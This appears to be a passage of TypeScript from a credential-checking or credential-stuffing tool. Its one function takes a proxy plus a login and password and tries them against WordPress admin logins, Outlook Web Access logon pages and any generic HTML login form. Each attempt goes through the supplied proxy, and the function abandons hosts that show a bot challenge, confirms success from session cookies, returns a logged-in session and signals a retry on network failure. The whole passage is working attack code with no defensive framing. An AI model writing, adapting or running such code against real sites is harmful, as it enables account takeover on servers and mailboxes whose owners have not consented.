  proxy: ProxyEntry,
  host: string,
  protocol: string,
  urlPath: string,
  login: string,
  password: string
): Promise<AuthedSession | "RETRY" | null> {
  const agent = agentFor(proxy);
  const jar = new CookieJar();
  const close = () => agent.close().catch(() => undefined);
  const req = (url: string, opts: { follow?: number; timeoutMs?: number } = {}) =>
    request({ url, jar, agent, timeoutMs: opts.timeoutMs ?? 9000, follow: opts.follow ?? 0 });
  try {
    const isWp = /wp-login|wp-admin/i.test(urlPath);
    const isOwa = /\/owa(\/|$)|logon\.aspx/i.test(urlPath) || /^webmail\./i.test(host);
    if (isWp) {
      let origin = `https://${host}`;
      let page: HttpResp;
      try {
        page = await req(`${origin}/wp-login.php`);
      } catch {
        origin = `http://${host}`;
        page = await req(`${origin}/wp-login.php`);
      }
      if (page.status >= 400 || !/user_login|wp-login|log\b/i.test(page.body.slice(0, 40000))) {
        await close();
        return null;
      }
      const body = new URLSearchParams({ log: login, pwd: password, "wp-submit": "Log In", redirect_to: `${origin}/wp-admin/`, testcookie: "1" }).toString();
      const post = await request({
        url: `${origin}/wp-login.php`,
        method: "POST",
        body,
        headers: { "content-type": "application/x-www-form-urlencoded", origin, referer: `${origin}/wp-login.php` },
        jar,
        agent,
        timeoutMs: 9000,
      });
      if (isChallenge(post) || !jar.names().some((n) => n.startsWith("wordpress_logged_in_"))) {
        await close();
        return null;
      }
      const land = await req(`${origin}/wp-admin/`, { follow: 2 });
      return { flow: "wordpress", host, landingUrl: land.finalUrl, landingBody: land.body, request: req, close };
    }
    if (isOwa) {
      let origin = `https://${host}`;
      const owaLogon = (o: string) => `${o}/owa/auth/logon.aspx?replaceCurrent=1&url=${encodeURIComponent(`${o}/owa/`)}`;
      let logonUrl = owaLogon(origin);
      let page: HttpResp;
      try {
        page = await req(logonUrl, { follow: 2 });
      } catch {
        origin = `http://${host}`;
        logonUrl = owaLogon(origin);
        page = await req(logonUrl, { follow: 2 });
      }
      if (page.status >= 400 || !/password/i.test(page.body.slice(0, 120000))) {
        await close();
        return null;
      }
      const params = new URLSearchParams();
      for (const h of parseHiddenInputs(page.body)) params.set(h.name, h.value);
      params.set("username", login);
      params.set("password", password);
      params.set("destination", `${origin}/owa/`);
      params.set("flags", "4");
      params.set("isUtf8", "1");
      const post = await request({
        url: logonUrl,
        method: "POST",
        body: params.toString(),
        headers: { "content-type": "application/x-www-form-urlencoded", origin, referer: logonUrl },
        jar,
        agent,
        timeoutMs: 9000,
      });
      if (isChallenge(post)) {
        await close();
        return null;
      }
      const loc = post.location ?? "";
      const authCookie = jar.names().some((n) => /cadata|ASPXAUTH|ClientId|PrivateCookies/i.test(n));
      if (!authCookie && !(post.status >= 300 && post.status < 400 && !/logon\.aspx/i.test(loc))) {
        await close();
        return null;
      }
      const land = await req(`${origin}/owa/`, { follow: 2 });
      return { flow: "owa", host, landingUrl: land.finalUrl, landingBody: land.body, request: req, close };
    }
    // Generic HTML login form
    const page = await req(`${protocol}//${host}${urlPath}`, { follow: 4 });
    if (isChallenge(page) || page.status >= 400) {
      await close();
      return null;
    }
    const form = pickLoginForm(parseForms(page.body, page.finalUrl));
    if (!form) {
      await close();
      return null;
    }
    const userField = pickUserField(form);
    const passField = form.fields.find((f) => f.type === "password");
    if (!userField || !passField) {
      await close();
      return null;
    }
    const params = new URLSearchParams();
    for (const f of form.fields) if (f.type === "hidden") params.set(f.name, f.value);
    params.set(userField.name, login);
    params.set(passField.name, password);
    const submit = form.fields.find((f) => f.type === "submit" || (f.type === "button" && /log|sign|submit|دخول/i.test(f.value + f.name)));
    if (submit) params.set(submit.name, submit.value);
    const isGet = form.method === "get";
    const postUrl = isGet ? `${form.action}${form.action.includes("?") ? "&" : "?"}${params.toString()}` : form.action;
    const post = await request({
      url: postUrl,
      method: isGet ? "GET" : "POST",
      body: isGet ? undefined : params.toString(),
      headers: isGet
        ? { referer: page.finalUrl }
        : { "content-type": "application/x-www-form-urlencoded", origin: new URL(form.action).origin, referer: page.finalUrl },
      jar,
      agent,
      timeoutMs: 9000,
    });
    if (isChallenge(post)) {
      await close();
      return null;
    }
    let landing: HttpResp = post;
    if (post.status >= 300 && post.status < 400 && post.location) landing = await req(post.location, { follow: 3 });
    if (isChallenge(landing)) {
      await close();
      return null;
    }
    if (pickLoginForm(parseForms(landing.body, landing.finalUrl))) {
      await close();
      return null;
    }
    return { flow: "generic", host, landingUrl: landing.finalUrl, landingBody: landing.body, request: req, close };
  } catch {
    await close();
    return "RETRY";
  }
}
